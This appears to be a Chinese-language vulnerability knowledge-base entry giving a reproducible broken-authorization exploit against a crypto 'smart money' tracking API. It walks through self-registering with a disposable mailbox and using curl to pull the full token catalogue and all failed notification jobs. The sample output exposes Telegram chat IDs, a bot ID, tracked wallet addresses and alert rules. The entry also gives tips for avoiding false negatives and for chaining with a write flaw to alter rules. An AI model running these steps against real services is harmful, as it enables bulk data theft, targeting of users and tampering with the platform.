# smart-money-api：低权账号越权读全量代币库 + 队列失败任务明细

## 一句话
一个 `role=user` / `isAdmin=false` / `permissions=[]` 的自助注册账号，可零管理员权限读两类高价值数据面：
1. `GET /api/v1/tokens` —— **无按用户过滤**，`meta.total` 即全站总量（本例 30689），可翻页拖全量代币库；元素不含 `userId`/`ownerId`/`createdBy`。
2. `GET /api/v1/queues/failed?queue=notifications&page=1&limit=100` —— 单请求即取回该队列全部失败 job（本例 65 条），逐条泄露被跟踪钱包地址、代币合约/符号、告警规则与置信度、**真实 Telegram chat id**（bot token 只有本体被脱敏，bot id 仍可见）。

## 前置
- 目标 443 可达；`curl -k --noproxy '*'` 直连（走代理会改写响应，本类目标最常见假阴性）；证书 CN 与 IP 不一致要 `-k`。
- 一个可收信邮箱自助注册（一次性邮箱域即可）：`POST /api/v1/auth/email-verification-code` → 收 6 位码 → `POST /api/v1/auth/register`。
- 无需任何 admin 权限，普通 Bearer token 即可；串行 ≥1.5s，只读。

## 复现步骤

### Step 0 取最低权限 JWT
```bash
H='https://<API_HOST>'; C=(--noproxy '*' -k -sS -A "$UA")
curl "${C[@]}" -X POST "$H/api/v1/auth/email-verification-code" \
  -H 'Content-Type: application/json' -d '{"email":"<MAILBOX>"}'          # 201 expiresIn=600
curl "${C[@]}" -X POST "$H/api/v1/auth/register" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<MAILBOX>","password":"<PASS>","verificationCode":"<CODE>"}'
#  → 201 {"data":{"accessToken":"...","user":{"role":"user","isAdmin":false,"permissions":[],"canManageOperations":false}}}
TOK='<accessToken>'
```

### Step 1 全量代币库（主判据）
```bash
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/tokens?page=1&pageSize=20"
#  → 200 {"success":true,"data":[{address,chain,createdAt,decimals,id,name,symbol}...],
#         "meta":{"page":1,"pageSize":20,"total":30689}}
```
判据三条：① `meta.total` 为全站总量（远大于任何单用户可见量）；② 元素**没有** `userId`/`ownerId`/`createdBy` 等归属字段；③ 用同 token 读 `/api/v1/wallets`、`/api/v1/signals`、`/api/v1/alerts` 应各自 `total=0`（这些面按用户隔离正常）——三条同时成立即「无按用户过滤」，可翻页拖全量。

### Step 2 队列失败任务（PII 面）
```bash
curl "${C[@]}" -H "Authorization: Bearer $TOK" \
  "$H/api/v1/queues/failed?queue=notifications&page=1&limit=100"
#  → 200 / ~106KB，data.total=65，jobs 全量返回
# 单条样本：
# {"id":"notifications:ef6b2ba7-...","attemptsMade":1,
#  "failedReason":"request to https://api.telegram.org/bot8587236453:[REDACTED]/sendMessage failed, reason: ",
#  "data":{"alertId":"...","notificationId":"...","channel":"telegram",
#   "destination":"5729762299","title":"Medium smart money activity",
#   "message":"EU2qRRsc... swap USER.","severity":"medium",
#   "signal":{"chain":"solana","confidence":62,"consensusWalletCount":1,"position":"NEW",
#    "reason":"观察活动钱包","ruleCode":"观察活动钱包","score":62,
#    "tokenAddress":"5wpvCAWGoe8mVQ82Ace7KQ2gQe8nm5QLthNRghBepump","tokenSymbol":"USER",
#    "transactionType":"swap","walletAddress":"EU2qRRsc..."}}}
```
泄漏面清单（按危害排序）：真实 Telegram chat id（可直接定向推送/骚扰/社工）→ 被跟踪钱包地址（可反查持仓与交易策略）→ 代币合约与符号（未公开的信号标的）→ 告警规则 `ruleCode`/`reason`/`confidence`（策略参数）。

### Step 3 队列名口径（必须做对照，否则会误判）
```bash
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/queues/failed"                          # total=0
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/queues/failed?queue=normalized-transactions"  # total=0
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/queues/failed?queue=smart-money-signals"       # total=0
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/queues/failed?queue=notifications&limit=100"   # total=65
```
**不带 `queue` 恒 total=0**：该接口不跨队列聚合，容易把「本接口无数据」误读成「全站无失败任务」。

## 判据 / 常见失败原因
1. `401/403`：token 失效或需要重新登录；先确认 `permissions` 为空数组再谈「低权」。
2. `/api/v1/tokens` 返回空：可能该实例把代币库改成按用户表；此时 `meta.total` 应与自建账号的实际持币数一致，不能称越权。
3. `queues/failed` 返回 total=0：**九成是没带 `queue=`**，或队列名拼错（注意是连字符：`normalized-transactions`、`smart-money-signals`、`notifications`）。
4. 分页参数被忽略：该端点用 `page`/`limit`，`limit=100` 可一次拿全；超过 100 要翻页。
5. 走代理会得到改写后的响应，务必 `--noproxy '*'`。
6. `[REDACTED]` 是服务端对 bot token 本的脱敏，不要据此认为「没有泄露」——bot id 与 chat id 都是真值。

## 影响
- 全量代币库（30689 行）可被任意注册用户拖走，等同于把平台的核心资产目录与采集范围公开。
- 队列失败任务把「谁在被跟踪、跟的是什么币、用什么规则、置信度多少、推到哪个 Telegram」整条业务链路暴露，可直接用于反向跟单、社工与对抗平台风控。
- 与同实例的写面漏洞（kb#28259，低权可 PATCH rules/telegram/rpc）组合，可先读规则再改规则，形成完整闭环。

## 关联
- 同产品写面（settings/{rules,telegram,rpc} 漏挂管理员守卫）见 kb#28259；本条是该条目里 `queues/*` 只读面的完整化与数据级取证。
- 同主机零鉴权面（`/api/v1/health` + `/api/docs-json` 73 条接口清单）见 kb#28208。
- 检索词：smart-money-api、/api/v1/tokens、queues/failed、queue=notifications、BullMQ、Telegram chat id、BOLA、unauthorized。